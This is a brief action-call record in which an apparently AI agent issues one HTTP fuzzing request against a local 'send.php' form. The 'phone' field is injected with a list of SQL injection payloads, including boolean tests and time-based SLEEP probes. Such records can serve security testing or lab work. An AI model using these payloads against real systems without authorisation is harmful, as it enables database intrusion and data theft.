# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"a","phone":"{{params(p)}}","subject":"s"},"fuzztag":true,"max-body-size":80,"max-requests":10,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"p":["1","1'","1')","1'-- -","1\"","1\\","1 AND 1=1","1 AND 1=2","1' AND SLEEP(3)-- -","1'||(SELECT SLEEP(3))||'"]}},"identifier":"probe_phone_time_boolean"}
```

